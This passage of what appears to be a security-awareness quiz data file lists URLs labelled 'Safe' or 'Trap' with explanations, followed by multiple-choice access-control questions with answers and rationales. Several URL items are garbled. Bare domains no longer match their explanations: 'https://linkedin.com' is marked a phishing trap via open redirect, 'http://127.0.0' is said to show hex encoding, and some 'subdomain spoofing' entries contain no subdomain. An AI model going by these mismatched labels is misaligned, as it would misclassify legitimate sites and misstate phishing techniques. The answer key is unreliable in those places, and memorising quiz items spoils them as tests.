      why: "Classic social media account takeover lure hosted on 'badge-review.net'."
    },
    {
      context: "Accessing Splunk Cloud search head",
      url: "https://splunkcloud.com",
      answer: "Safe",
      why: "Official Splunk Cloud tenant subdomain under 'splunkcloud.com'."
    },
    {
      context: "Browser address bar showing local file execution",
      url: "file:///C:/Users/Public/Downloads/Invoice_2026.html",
      answer: "Trap",
      why: "Opening a downloaded local '.html' file via 'file:///' is a hallmark of HTML smuggling phishing pages."
    },
    {
      context: "Checking Mozilla MDN Web Security headers guide",
      url: "https://mozilla.org",
      answer: "Safe",
      why: "Official Mozilla Developer Network domain ('mozilla.org')."
    },
    {
      context: "Citibank wire transfer confirmation link",
      url: "https://citi.com",
      answer: "Safe",
      why: "Official Citibank online banking domain ('citi.com')."
    },
    {
      context: "Telegram Desktop verification message link",
      url: "https://telegram-security-bot.com",
      answer: "Trap",
      why: "Unofficial domain ('telegram-security-bot.com') attempting to steal Telegram login codes; the real domain is 'telegram.org'."
    },
    {
      context: "Signing into PagerDuty on-call schedule",
      url: "https://pagerduty.com",
      answer: "Safe",
      why: "Official PagerDuty workspace subdomain ('pagerduty.com')."
    },
    {
      context: "Google Workspace storage quota upgrade link",
      url: "https://storage-expand.org",
      answer: "Trap",
      why: "Subdomain spoofing: the actual domain is 'storage-expand.org', not 'google.com'."
    },
    {
      context: "Checking Kali Linux official tools documentation",
      url: "https://kali.org",
      answer: "Safe",
      why: "Official Kali Linux domain ('kali.org')."
    },
    {
      context: "Discord Nitro free gift link from a DM",
      url: "https://dlscord.com",
      answer: "Trap",
      why: "Typosquatting: 'dlscord.com' uses a lowercase 'L' instead of 'i' to steal Discord tokens."
    },
    {
      context: "Accessing MongoDB Atlas cloud database console",
      url: "https://mongodb.com",
      answer: "Safe",
      why: "Official MongoDB Atlas cloud domain ('mongodb.com')."
    },
    {
      context: "American Express card suspension alert link",
      url: "https://americanexpress.com",
      answer: "Safe",
      why: "Official American Express login domain ('americanexpress.com')."
    },
    {
      context: "OneDrive shared spreadsheet link with raw IP port",
      url: "http://45.133.1",
      answer: "Trap",
      why: "Unencrypted HTTP connection to a raw IP address on port 8080 impersonating OneDrive."
    },
    {
      context: "Checking Postman API platform workspace",
      url: "https://postman.co",
      answer: "Safe",
      why: "Official Postman web workspace domain ('postman.co')."
    },
    {
      context: "Coinbase account withdrawal freeze link",
      url: "https://coinbase-support-desk.com",
      answer: "Trap",
      why: "Unofficial domain ('coinbase-support-desk.com') instead of 'coinbase.com'."
    },
    {
      context: "Signing into Duo Security Admin Panel",
      url: "https://duosecurity.com",
      answer: "Safe",
      why: "Official Cisco Duo administrative console subdomain ('duosecurity.com')."
    },
    {
      context: "Blob URI credential harvesting page",
      url: "blob:https://evil-site.net",
      answer: "Trap",
      why: "A 'blob:' URI generated in browser memory by a malicious script to evade static URL blocklists."
    },
    {
      context: "Checking GitLab repository merge requests",
      url: "https://gitlab.com",
      answer: "Safe",
      why: "Official GitLab SaaS domain ('gitlab.com')."
    },
    {
      context: "WeTransfer file download link from unknown sender",
      url: "https://file-gateway.net",
      answer: "Trap",
      why: "Subdomain spoofing: the actual registered domain is 'file-gateway.net', not 'wetransfer.com'."
    },
    {
      context: "Accessing Twilio console messaging logs",
      url: "https://twilio.com",
      answer: "Safe",
      why: "Official Twilio console domain ('twilio.com')."
    },
    {
      context: "Steam gaming account trade offer link",
      url: "https://steamcommunity.com",
      answer: "Safe",
      why: "Official Valve Steam Community domain ('steamcommunity.com')."
    },
    {
      context: "Fake Steam community trade link",
      url: "https://steamcommunlty.com",
      answer: "Trap",
      why: "Typosquatting: 'steamcommunlty.com' swaps 'i' for 'l' to hijack Steam accounts."
    },
    {
      context: "Checking Sentry application error tracking",
      url: "https://sentry.io",
      answer: "Safe",
      why: "Official Sentry SaaS tenant subdomain ('sentry.io')."
    },
    {
      context: "Microsoft Authenticator MFA reset link",
      url: "https://microsoft.com",
      answer: "Safe",
      why: "Official Microsoft My Sign-Ins security management portal ('microsoft.com')."
    },
    {
      context: "Fake Microsoft MFA security info portal",
      url: "https://mysignins-microsoft.com",
      answer: "Trap",
      why: "Hyphenated lookalike domain ('mysignins-microsoft.com') instead of a true '.microsoft.com' subdomain."
    },
    {
      context: "Checking Linear engineering issue tracker",
      url: "https://linear.app",
      answer: "Safe",
      why: "Official Linear domain ('linear.app')."
    },
    {
      context: "UPS delivery address update SMS link",
      url: "https://com-track-delivery.info",
      answer: "Trap",
      why: "The real domain is 'com-track-delivery.info', not 'ups.com'."
    },
    {
      context: "Accessing Cloudflare Zero Trust dashboard",
      url: "https://cloudflare.com",
      answer: "Safe",
      why: "Official Cloudflare Zero Trust portal under 'cloudflare.com'."
    },
    {
      context: "Open redirect chained through LinkedIn",
      url: "https://linkedin.com",
      answer: "Trap",
      why: "Abuses LinkedIn's redirect parameter to forward victims to an external '.xyz' credential harvester."
    },
    {
      context: "Checking HubSpot CRM contacts",
      url: "https://hubspot.com",
      answer: "Safe",
      why: "Official HubSpot application domain ('hubspot.com')."
    },
    {
      context: "Fake Zoom enterprise SSO login",
      url: "https://meeting-auth.com",
      answer: "Trap",
      why: "Subdomain spoofing: the registered domain is 'meeting-auth.com', not 'zoom.us'."
    },
    {
      context: "Downloading 7-Zip file archiver",
      url: "https://7-zip.org",
      answer: "Safe",
      why: "Official 7-Zip project domain ('7-zip.org')."
    },
    {
      context: "Fake 7-Zip download from search ad",
      url: "https://7zip-windows-download.net",
      answer: "Trap",
      why: "Malvertising lookalike domain ('7zip-windows-download.net') serving trojanized installers."
    },
    {
      context: "Checking Asana team project timeline",
      url: "https://asana.com",
      answer: "Safe",
      why: "Official Asana web application domain ('asana.com')."
    },
    {
      context: "URL using hexadecimal IP encoding to hide destination",
      url: "http://127.0.0",
      answer: "Trap",
      why: "Hexadecimal IP obfuscation ('0x7f000001' = 127.0.0.1) is used to bypass naive URL filters and confuse users."
    }
  ],
  auth: [
       {
      prompt: "A summer marketing intern submits a ticket requesting Domain Admin privileges so they can install Adobe Illustrator on their laptop.",
      options: [
        "Deny and deploy Adobe Illustrator via self-service MDM",
        "Grant temporary Domain Admin access for thirty days",
        "Share the IT helpdesk admin password inside Slack chat",
        "Add the marketing intern to Enterprise Admins group"
      ],
      answer: "Deny and deploy Adobe Illustrator via self-service MDM",
      why: "Least privilege forbids granting Domain Admin rights for routine software installations; use managed app deployment instead."
    },
    {
      prompt: "An engineer transfers from the Cloud Infrastructure team to Product Marketing. What should happen to their AWS production IAM permissions?",
      options: [
        "Revoke all AWS infrastructure permissions upon transfer",
        "Leave them active in case Cloud Infra needs extra help",
        "Convert their IAM role to read-only across prod data",
        "Wait until next year's annual compliance audit review"
      ],
      answer: "Revoke all AWS infrastructure permissions upon transfer",
      why: "Privilege creep occurs when old permissions linger after internal job transfers; access must match current job duties."
    },
    {
      prompt: "A developer asks to both write production payment code AND approve their own pull requests for deployment without peer review.",
      options: [
        "Deny and enforce Separation of Duties peer approval",
        "Approve if the developer promises to test locally first",
        "Disable branch protection rules during weekend hours",
        "Allow self-approval for code changes under 50 lines"
      ],
      answer: "Deny and enforce Separation of Duties peer approval",
      why: "Separation of Duties prevents a single individual from unilaterally introducing malicious or unreviewed code into production."
    },
    {
      prompt: "A third-party HVAC contractor needs remote access to view building thermostat telemetry on an isolated IoT VLAN for 2 weeks.",
      options: [
        "Provision time-bound MFA account scoped to IoT VLAN",
        "Give them a permanent corporate Active Directory login",
        "Open Remote Desktop port 3389 directly to internet",
        "Share a generic vendor password used by contractors"
      ],
      answer: "Provision time-bound MFA account scoped to IoT VLAN",
      why: "Vendor access must be uniquely attributable, time-bound, MFA-enforced, and segmented to the exact system needed."
    },
    {
      prompt: "Four SOC analysts share a single 'soc_admin@company.com' login for the EDR console because individual licenses cost extra.",
      options: [
        "Enforce individual named accounts for audit trails",
        "Approve as long as they rotate the password quarterly",
        "Store the shared password inside a pinned Slack post",
        "Disable MFA on the shared account for easy sign-ins"
      ],
      answer: "Enforce individual named accounts for audit trails",
      why: "Shared accounts destroy non-repudiation, making it impossible to trace who performed an action during an audit or breach."
    },
    {
      prompt: "An employee is terminated involuntarily at 10:00 AM. When should their SSO, VPN, email, and badge access be revoked?",
      options: [
        "Immediately prior to or at the exact termination time",
        "At 5:00 PM at the close of the normal business day",
        "After the employee mails back their laptop next week",
        "During the scheduled monthly HR roster cleanup sync"
      ],
      answer: "Immediately prior to or at the exact termination time",
      why: "Immediate deprovisioning prevents disgruntled insiders from deleting data, exfiltrating files, or sabotaging systems."
    },
    {
      prompt: "A junior analyst asks for permanent write access to the production SIEM index retention settings so they can tweak dashboards.",
      options: [
        "Grant dashboard-builder access and lock retention",
        "Grant full production SIEM administrator privileges",
        "Disable audit logging of SIEM configuration edits",
        "Give them root SSH access to the SIEM indexer host"
      ],
      answer: "Grant dashboard-builder access and lock retention",
      why: "Granting only the permissions needed to build dashboards protects log integrity from accidental or malicious tampering."
    },
    {
      prompt: "Your company creates two emergency 'Break-Glass' Global Admin cloud accounts in case the primary SSO provider goes down.",
      options: [
        "Store FIDO2 keys in safe and alert on any sign-in",
        "Assign them to senior engineers for daily admin tasks",
        "Use a simple memorable password without MFA prompts",
        "Save the emergency credentials on a public wiki page"
      ],
      answer: "Store FIDO2 keys in safe and alert on any sign-in",
      why: "Break-glass accounts must be tightly secured, never used for daily work, and trigger high-severity alerts whenever accessed."
    },
    {
      prompt: "A sales manager requests access to view all HR salary spreadsheets across the entire company to benchmark their team.",
      options: [
        "Deny and ask HR to share anonymized salary ranges",
        "Share the master HR payroll folder with the manager",
        "Grant read-only access to the entire HR shared drive",
        "Email the raw employee payroll CSV file to sales"
      ],
      answer: "Deny and ask HR to share anonymized salary ranges",
      why: "Need-to-know and data minimization protect sensitive PII and compensation records from unauthorized exposure."
    },
    {
      prompt: "An application needs to read objects from one specific S3 bucket (`prod-invoices-2026`). Which IAM policy follows best practice?",
      options: [
        "Allow s3:GetObject scoped strictly to that bucket ARN",
        "Attach managed AmazonS3FullAccess to the app role",
        "Allow s3:* wildcard actions on Resource: * globally",
        "Make the S3 bucket public so no IAM keys are needed"
      ],
      answer: "Allow s3:GetObject scoped strictly to that bucket ARN",
      why: "Scoping both the action (`GetObject`) and resource ARN enforces strict least privilege."
    },
    {
      prompt: "A user requests an exception to bypass MFA on their corporate email because they frequently travel to areas with weak cell signal.",
      options: [
        "Deny bypass and issue offline FIDO2 key or TOTP app",
        "Disable MFA prompts on their account permanently",
        "Switch their MFA verification to SMS texts only",
        "Allow password-only email logins on mobile phones"
      ],
      answer: "Deny bypass and issue offline FIDO2 key or TOTP app",
      why: "FIDO2 security keys and TOTP authenticator apps work completely offline without cellular service."
    },
    {
      prompt: "During a quarterly user access review, a department head rubber-stamps 'Approve All' for 85 employees in 12 seconds.",
      options: [
        "Invalidate review and require genuine verification",
        "Accept the sign-off since it met the deadline date",
        "Automatically renew all permissions for two years",
        "Cancel future access reviews to save manager time"
      ],
      answer: "Invalidate review and require genuine verification",
      why: "Rubber-stamping undermines access certification controls and allows stale privileges to persist."
    },
    {
      prompt: "A database administrator asks to also hold the role of Security Auditor who reviews database access logs.",
      options: [
        "Deny so no administrator audits their own activity",
        "Approve to streamline quarterly compliance audits",
        "Allow as long as database logs export each month",
        "Grant security auditor rights only on weekends"
      ],
      answer: "Deny so no administrator audits their own activity",
      why: "Separation of Duties requires independent oversight so privileged admins cannot conceal unauthorized actions."
    },
    {
      prompt: "An employee wants to connect a free third-party AI note-taker app to their corporate Google Workspace, requesting full read/write access to all emails and Drive files.",
      options: [
        "Block unapproved OAuth apps and run security review",
        "Let every employee approve any OAuth scopes wanted",
        "Approve it immediately if the website looks clean",
        "Disable OAuth app consent restrictions tenant-wide"
      ],
      answer: "Block unapproved OAuth apps and run security review",
      why: "Unvetted OAuth apps with broad scopes create shadow-IT data exposure and supply-chain breach risks."
    },
    {
      prompt: "A senior Linux engineer needs root privileges on production servers for a 2-hour database migration.",
      options: [
        "Grant Just-In-Time elevation expiring after 2 hours",
        "Add their user account permanently to root group",
        "Give them the shared root password for their notes",
        "Disable sudo password prompts permanently on hosts"
      ],
      answer: "Grant Just-In-Time elevation expiring after 2 hours",
      why: "Just-In-Time elevation eliminates standing privileges and shrinks the window of exposure if an account is compromised."
    },
    {
      prompt: "A new hire starts on Monday in Customer Support. What is the cleanest, safest way to assign their application permissions?",
      options: [
        "Assign them to standard Customer_Support_Tier1 RBAC",
        "Clone a senior support lead who worked in Billing",
        "Grant broad admin access first and trim it later",
        "Copy permissions from a random person in the office"
      ],
      answer: "Assign them to standard Customer_Support_Tier1 RBAC",
      why: "Role-Based Access Control (RBAC) ensures consistent baseline permissions without copying accumulated privilege creep."
    },
    {
      prompt: "A finance clerk submits a request to both create new vendor bank profiles AND approve wire disbursements over $10,000.",
      options: [
        "Deny and split vendor setup from payment approval",
        "Approve for trusted staff with over 5 years tenure",
        "Allow if individual wire amounts stay under $50k",
        "Disable dual-control checks during quarter-end rush"
      ],
      answer: "Deny and split vendor setup from payment approval",
      why: "Splitting vendor creation and payment authorization prevents internal invoice fraud."
    },
    {
      prompt: "An automated CI/CD deployment pipeline needs to push container images to AWS ECR. Should it use a human developer's IAM user credentials?",
      options: [
        "No, use short-lived OIDC tokens or scoped IAM role",
        "Yes, using a senior developer's keys is fastest",
        "Yes, if the developer shares MFA codes with build",
        "Store root AWS credentials inside the Git repo"
      ],
      answer: "No, use short-lived OIDC tokens or scoped IAM role",
      why: "Workload identity federation (OIDC) avoids long-lived static credentials and decouples automation from human accounts."
    },
    {
      prompt: "A remote worker asks to use their personal, unmanaged home Windows PC to download customer PII spreadsheets via webmail.",
      options: [
        "Block downloads on unmanaged PCs via policy",
        "Allow downloads if they promise to delete files",
        "Email spreadsheets to their personal Gmail inbox",
        "Disable Conditional Access device compliance rules"
      ],
      answer: "Block downloads on unmanaged PCs via policy",
      why: "Unmanaged personal computers lack corporate EDR, disk encryption, and DLP controls."
    },
    {
      prompt: "An old service account (`svc_legacy_report`) has not authenticated in 190 days, and nobody knows which app owns it.",
      options: [
        "Disable first, monitor for impact, then delete",
        "Leave it enabled indefinitely with old password",
        "Add it to Domain Admins to avoid access errors",
        "Delete all historical audit logs mentioning it"
      ],
      answer: "Disable first, monitor for impact, then delete",
      why: "Disabling dormant accounts neutralizes takeover risk while allowing safe rollback before permanent deletion."
    },
    {
      prompt: "A helpdesk technician receives a chat message from an unverified account claiming to be the CTO asking for a temporary password reset.",
      options: [
        "Verify identity via live video or known callback",
        "Reset the password immediately and paste in chat",
        "Disable MFA on the CTO's account to save time",
        "Send a password reset link to external Gmail"
      ],
      answer: "Verify identity via live video or known callback",
      why: "Strict identity verification stops helpdesk social engineering impersonation attacks."
    },
    {
      prompt: "A project team requests a shared network folder where all 15 members have 'Full Control' permissions, including changing folder ACLs.",
      options: [
        "Grant Modify to team and restrict ACLs to admins",
        "Grant Full Control to everyone on the team share",
        "Set share permissions to Everyone: Full Control",
        "Disable NTFS security permissions on file server"
      ],
      answer: "Grant Modify to team and restrict ACLs to admins",
      why: "'Modify' lets users create and edit files without allowing them to lock out administrators or alter security ACLs."
    },
    {
      prompt: "An employee goes on a 3-month medical/parental leave of absence. What should happen to their active VPN and SSO sessions?",
      options: [
        "Temporarily suspend sign-ins and revoke sessions",
        "Leave VPN and email active on personal devices",
        "Share their login credentials with a coworker",
        "Delete their user profile and emails permanently"
      ],
      answer: "Temporarily suspend sign-ins and revoke sessions",
      why: "Suspending accounts during extended leaves prevents unmonitored credential compromise while preserving data for their return."
    },
    {
      prompt: "A developer stores database connection strings inside an unencrypted `.env` file committed to an internal Git repo accessible to all 400 employees.",
      options: [
        "Rotate credentials, scrub Git, and use Vault",
        "Leave them in Git since only staff see the repo",
        "Encode the database password using Base64 text",
        "Rename the file from .env to config.bak safely"
      ],
      answer: "Rotate credentials, scrub Git, and use Vault",
      why: "Secrets belong in dedicated secret vaults with access auditing, never in source control."
    },
    {
      prompt: "Your organization enforces passwordless FIDO2 passkeys for all corporate SSO logins. A user asks if they still need a complex 20-character password.",
      options: [
        "No because FIDO2 passkeys stop phishing reuse",
        "Yes, type a 20-character password every 15 mins",
        "No, use a 4-digit PIN shared across websites",
        "Yes, passwords beat hardware-backed cryptography"
      ],
      answer: "No because FIDO2 passkeys stop phishing reuse",
      why: "FIDO2/WebAuthn binds cryptographic keys to the exact origin domain, stopping credential phishing completely."
    },
    {
      prompt: "A security analyst needs to inspect a suspicious phishing attachment safely. Should they open it using their daily corporate email account on their primary laptop?",
      options: [
        "No, detonate inside an isolated malware sandbox",
        "Yes, opening in Outlook with admin is safe",
        "Yes, as long as Wi-Fi is turned off after click",
        "Forward it to coworkers to test on their PCs"
      ],
      answer: "No, detonate inside an isolated malware sandbox",
      why: "Never open suspected malware on a production workstation or privileged account."
    },
    {
      prompt: "An external auditor asks for read-only access to view AWS CloudTrail logs and IAM configurations for 1 week.",
      options: [
        "Assign SecurityAudit read-only role with MFA",
        "Grant AdministratorAccess to avoid permissions",
        "Export all IAM access keys and email auditor",
        "Create a permanent IAM user without MFA rules"
      ],
      answer: "Assign SecurityAudit read-only role with MFA",
      why: "Read-only audit roles give full configuration visibility without allowing any resource modifications."
    },
    {
      prompt: "A marketing coordinator asks for permission to publish posts directly to the company's official X/LinkedIn accounts without approval workflows.",
      options: [
        "Enforce two-person approval workflow with MFA",
        "Share social media passwords in a Google Doc",
        "Disable 2FA so multiple staff log in smoothly",
        "Allow unreviewed posting from personal phones"
      ],
      answer: "Enforce two-person approval workflow with MFA",
      why: "Corporate social accounts are prime targets for account takeover and brand reputational damage."
    },
    {
      prompt: "A Linux server administrator configures SSH login on a public-facing bastion host. Which authentication configuration is safest?",
      options: [
        "SSH keys + MFA with root and password login off",
        "Allowing root password login over SSH port 22",
        "Using one passphrase-free key across 50 hosts",
        "Disabling strict host key verification globally"
      ],
      answer: "SSH keys + MFA with root and password login off",
      why: "Disabling password authentication and direct root SSH login eliminates automated SSH brute-force attacks."
    },
    {
      prompt: "A customer support agent requests permission to export the entire 2-million-row customer database to CSV to troubleshoot one user's billing issue.",
      options: [
        "Deny bulk export and allow single-record lookup",
        "Allow full database CSV exports for all agents",
        "Give the agent direct SQL SELECT * prod access",
        "Disable DLP security alerts on CSV downloads"
      ],
      answer: "Deny bulk export and allow single-record lookup",
      why: "Restricting bulk data exports dramatically limits the blast radius if a support agent's account is compromised."
    },
    {
      prompt: "An employee leaves their unlocked corporate laptop unattended at an airport gate while boarding.",
      options: [
        "Enforce 2 to 5 min auto-lock and disk encryption",
        "Leave screen unlocked for airport security",
        "Disable BitLocker to speed up laptop boots",
        "Write the login password on a sticky note"
      ],
      answer: "Enforce 2 to 5 min auto-lock and disk encryption",
      why: "Short inactivity screen-lock timeouts paired with full-disk encryption protect physical endpoints when unattended or stolen."
    },
    {
      prompt: "A developer asks why their production Kubernetes pod is blocked from running as `UID 0` (root) by Pod Security Standards.",
      options: [
        "Non-root containers limit container escape risk",
        "Kubernetes does not support Linux user IDs",
        "Running as root slows down JSON API parsing",
        "Non-root pods automatically encrypt packets"
      ],
      answer: "Non-root containers limit container escape risk",
      why: "Running containers as unprivileged users limits damage if an attacker exploits a vulnerability inside the container."
    },
    {
      prompt: "Your company acquires a smaller startup and wants to connect both corporate networks immediately via an unrestricted site-to-site VPN tunnel.",
      options: [
        "Isolate first, assess risk, allow needed ports",
        "Bridge both networks completely on Day 1",
        "Import all startup users into Domain Admins",
        "Turn off firewalls between the two networks"
      ],
      answer: "Isolate first, assess risk, allow needed ports",
      why: "M&A integrations are a major source of inherited breaches; segment first and verify security posture before connecting."
    },
    {
      prompt: "A team lead wants to give all 30 developers `Owner` permissions on the shared production cloud subscription to avoid filing IAM tickets.",
      options: [
        "Use peer-reviewed Terraform IaC pipelines",
        "Grant Owner to all developers for speed",
        "Share one root cloud login across engineering",
        "Disable CloudTrail alerts on IAM policy edits"
      ],
      answer: "Use peer-reviewed Terraform IaC pipelines",
      why: "Automating cloud changes via peer-reviewed IaC pipelines provides speed without giving humans standing production admin rights."
    },
    {
      prompt: "A SaaS vendor requests admin-level API access to your company directory to sync employee profile photos.",
      options: [
        "Scope API token strictly to read basic profile",
        "Grant Directory.ReadWrite.All so sync works",
        "Give the vendor a Global Administrator role",
        "Export full Active Directory database weekly"
      ],
      answer: "Scope API token strictly to read basic profile",
      why: "Third-party integrations should receive only the minimal read-only attributes required for their function."
    },
    {
      prompt: "An employee reports receiving an unexpected MFA prompt while they are asleep, and denies it. Should you also force a password reset?",
      options: [
        "Yes because unexpected MFA proves password leak",
        "No because denying means password is secret",
        "Only if they receive over 50 push prompts",
        "Disable MFA so prompts stop waking them up"
      ],
      answer: "Yes because unexpected MFA proves password leak",
      why: "MFA only triggers after primary password verification succeeds, meaning the password is already compromised."
    },
    {
      prompt: "A compliance policy requires encrypting all sensitive customer data 'at rest' and 'in transit'. Which combination satisfies both?",
      options: [
        "AES-256 encryption at rest + TLS 1.3 in transit",
        "Base64 encoding at rest + plain HTTP in transit",
        "ZIP password at rest + cleartext Telnet transit",
        "MD5 hashing at rest + unencrypted FTP transit"
      ],
      answer: "AES-256 encryption at rest + TLS 1.3 in transit",
      why: "Modern symmetric encryption (AES-256) protects stored data, while TLS protects data moving over networks."
    },
    {
      prompt: "A new mobile app feature asks users for permission to access Contacts, Microphone, and Precise GPS Location just to scan a QR code.",
      options: [
        "Deny extra permissions and request Camera only",
        "Request all device permissions upfront anyway",
        "Silently collect GPS location in background",
        "Store contact lists on an unencrypted server"
      ],
      answer: "Deny extra permissions and request Camera only",
      why: "Data minimization and least privilege apply to mobile app permissions as well as enterprise accounts."
    },
    {
      prompt: "An administrator wants to configure password policies following modern NIST SP 800-63B guidelines. Which rule aligns best?",
      options: [
        "Enforce 12+ chars, breach checks, no 60-day rot",
        "Force 30-day resets with predictable symbols",
        "Limit user passwords to 8 characters maximum",
        "Allow Password123! if changed every month"
      ],
      answer: "Enforce 12+ chars, breach checks, no 60-day rot",
      why: "NIST guidelines favor long passphrases, breached-password screening, and MFA over frequent forced resets."
    },
    {
      prompt: "A contractor's 6-month engagement ends today, but their manager says they 'might' rehire them next month and asks to keep their account active.",
      options: [
        "Disable account today and re-provision if hired",
        "Leave the contractor account active for 60 days",
        "Convert the account into a shared team login",
        "Remove MFA so they check email occasionally"
      ],
      answer: "Disable account today and re-provision if hired",
      why: "Active accounts with no active contract or business justification are high-risk orphaned accounts."
    },
    {
      prompt: "A production web server needs to send transactional emails via an external SMTP API. Where should the API key be injected at runtime?",
      options: [
        "Loaded at runtime from Secrets Manager / Vault",
        "Hardcoded inside frontend JavaScript bundles",
        "Committed in plaintext inside settings.py",
        "Passed as a visible URL query parameter"
      ],
      answer: "Loaded at runtime from Secrets Manager / Vault",
      why: "Runtime secret injection keeps credentials out of source code, container images, and client browsers."
    },
    {
      prompt: "A security team notices that 95% of employees have local administrator rights on their Windows laptops.",
      options: [
        "Remove standing local admin and deploy EPM",
        "Leave local admin on so helpdesk gets fewer calls",
        "Disable User Account Control prompts globally",
        "Give everyone Domain Admin rights too"
      ],
      answer: "Remove standing local admin and deploy EPM",
      why: "Removing standing local admin stops most drive-by malware and ransomware from installing system-wide."
    },
    {
      prompt: "A developer asks for production database write access to manually fix a corrupted customer billing record.",
      options: [
        "Require change ticket, peer review, and audit",
        "Give the developer permanent db_owner rights",
        "Let them edit prod tables without audit logs",
        "Disable database backups during manual edits"
      ],
      answer: "Require change ticket, peer review, and audit",
      why: "Controlled, audited production changes prevent accidental data corruption and unauthorized manipulation."
    },
    {
      prompt: "An employee wants to forward all their work emails automatically to their personal Gmail address so they can read them on their home tablet.",
      options: [
        "Block external auto-forwarding and use MDM apps",
        "Allow automatic external forwarding for staff",
        "Approve if employee uses strong Gmail password",
        "Disable DLP scanning on forwarded emails"
      ],
      answer: "Block external auto-forwarding and use MDM apps",
      why: "Auto-forwarding corporate email to personal accounts causes uncontrolled data leakage and mimics BEC persistence rules."
    },
    {
      prompt: "Your security operations team uses a dedicated Privileged Access Workstation (PAW) model for Tier-0 Domain Admins.",
      options: [
        "Block web browsing and email on Tier-0 PAWs",
        "Allow personal email and social media on PAWs",
        "Use PAWs as conference room presentation PCs",
        "Disable endpoint EDR on PAWs for speed"
      ],
      answer: "Block web browsing and email on Tier-0 PAWs",
      why: "Isolating Tier-0 administration from phishing and web-borne malware protects the keys to the kingdom."
    },
    {
      prompt: "A cloud storage bucket holds public marketing brochures alongside private unreleased financial earnings PDFs.",
      options: [
        "Separate into distinct public and private buckets",
        "Keep both in one public bucket and hide links",
        "Rely on obscure file names to protect PDFs",
        "Disable S3 bucket server access logging"
      ],
      answer: "Separate into distinct public and private buckets",
      why: "Mixing public and confidential data classifications in one container leads to accidental data exposure."
    },
    {
      prompt: "An API key for a geolocation service has no IP allowlist or HTTP referrer restriction and is used in a public web frontend.",
      options: [
        "Restrict key to approved domains and set quotas",
        "Leave unrestricted since location isn't a secret",
        "Replace it with your AWS root access key",
        "Disable rate limiting so maps load faster"
      ],
      answer: "Restrict key to approved domains and set quotas",
      why: "Unrestricted frontend API keys can be stolen and abused by third parties to run up massive cloud bills."
    },
    {
      prompt: "A security policy classifies data into four tiers: Public, Internal, Confidential, and Restricted. Which tier applies to customer SSNs and payment card numbers?",
      options: [
        "Restricted tier with encryption and strict logs",
        "Public tier open to external internet users",
        "Internal tier accessible by all employees",
        "Unclassified tier requiring zero controls"
      ],
      answer: "Restricted tier with encryption and strict logs",
      why: "Regulated PII and PCI data require the highest classification tier and strictest technical controls."
    },
    {
      prompt: "A manager asks IT to export a departing employee's entire mailbox and OneDrive before their last day without HR or Legal approval.",
      options: [
        "Require HR and Legal sign-off before exporting",
        "Export mailbox immediately on verbal request",
        "Give manager the departing user's password",
        "Post mailbox archive in a shared Teams channel"
      ],
      answer: "Require HR and Legal sign-off before exporting",
      why: "Privacy laws and corporate governance require documented HR/Legal sign-off for employee data access."
    },
    {
      prompt: "An engineering team asks if they can disable TLS certificate verification (`verify=False`) in production Python microservices to fix an internal self-signed cert error.",
      options: [
        "Deny and install internal CA root cert properly",
        "Approve verify=False across all prod services",
        "Downgrade internal API calls to plain HTTP",
        "Ignore TLS certificate warnings permanently"
      ],
      answer: "Deny and install internal CA root cert properly",
      why: "Disabling certificate verification exposes traffic to silent Man-in-the-Middle interception."
    }
      ,{
      prompt: "A remote employee asks to use a public airport Wi-Fi hotspot to access internal financial dashboards without connecting to the corporate VPN.",
      options: [
        "Require full-tunnel VPN and MFA for financial apps",
        "Allow direct access over open airport Wi-Fi alone",
        "Disable HTTPS certificate checks on public Wi-Fi",
        "Ask the employee to turn off their laptop firewall"
      ],
      answer: "Require full-tunnel VPN and MFA for financial apps",
      why: "VPN encryption and Zero Trust device/MFA posture checks protect traffic on untrusted public networks."
    },
    {
      prompt: "A junior developer requests `AdministratorAccess` on the production AWS account so they can check why an S3 bucket upload is failing.",
      options: [
        "Grant temporary read-only IAM check or pair debug",
        "Attach AdministratorAccess permanently to their user",
        "Share the AWS root account login and MFA device",
        "Make the S3 bucket public to test file uploads"
      ],
      answer: "Grant temporary read-only IAM check or pair debug",
      why: "Troubleshooting permission errors never justifies full production administrator privileges."
    },
    {
      prompt: "Your company hires an external penetration testing firm for a 1-week black-box assessment of your public web apps.",
      options: [
        "Require signed Rules of Engagement and stop contacts",
        "Let them test any IP range without written sign-off",
        "Disable all WAF and SIEM logging during the test",
        "Give them Domain Admin credentials for black-box"
      ],
      answer: "Require signed Rules of Engagement and stop contacts",
      why: "Written authorization and clear Rules of Engagement protect both the organization and testers legally and operationally."
    },
    {
      prompt: "An executive assistant asks for the executive's corporate password so they can manage calendar invites and reply to emails.",
      options: [
        "Deny password sharing and set native delegation",
        "Approve password sharing between exec and staff",
        "Write the password inside a shared OneNote file",
        "Disable MFA prompts on the executive's account"
      ],
      answer: "Deny password sharing and set native delegation",
      why: "Native delegation provides granular access and preserves individual audit attribution without sharing passwords."
    },
    {
      prompt: "A web application stores user passwords in its database using unsalted SHA-256 hashes.",
      options: [
        "Upgrade to slow salted Argon2id or bcrypt hashing",
        "Keep unsalted SHA-256 since it is cryptographic",
        "Switch to Base64 encoding for faster user logins",
        "Store passwords in AES-encrypted reversible rows"
      ],
      answer: "Upgrade to slow salted Argon2id or bcrypt hashing",
      why: "Fast general-purpose hashes like SHA-256 can be cracked at billions of guesses per second on modern GPUs."
    },
    {
      prompt: "An IT administrator wants to run scheduled vulnerability scans against production servers using authenticated credentials.",
      options: [
        "Use dedicated least-privilege IP-restricted account",
        "Run scans using the Enterprise Admin domain login",
        "Disable auth and use unauthenticated port checks",
        "Store scanner credentials in a public GitHub gist"
      ],
      answer: "Use dedicated least-privilege IP-restricted account",
      why: "Dedicated, IP-restricted scanner accounts minimize risk while giving accurate patch visibility."
    },
    {
      prompt: "A user reports they accidentally uploaded a confidential customer list to a public ChatGPT/LLM web interface.",
      options: [
        "Escalate to Security, delete chat, enforce DLP",
        "Ignore it since AI chatbots never retain prompts",
        "Upload the rest of the database to test leakage",
        "Disable browser HTTPS proxy logging on laptops"
      ],
      answer: "Escalate to Security, delete chat, enforce DLP",
      why: "Sensitive corporate or customer data entered into unapproved consumer AI tools constitutes unauthorized data disclosure."
    },
    {
      prompt: "A startup stores all employee laptops' BitLocker recovery keys on a shared network drive accessible to 'Everyone'.",
      options: [
        "Move keys into Entra ID / AD with RBAC and logs",
        "Save recovery keys on a USB taped to server rack",
        "Disable BitLocker encryption to avoid key storage",
        "Email every employee's recovery key to all-staff"
      ],
      answer: "Move keys into Entra ID / AD with RBAC and logs",
      why: "Anyone who can read a BitLocker recovery key can decrypt a lost or stolen laptop."
    },
    {
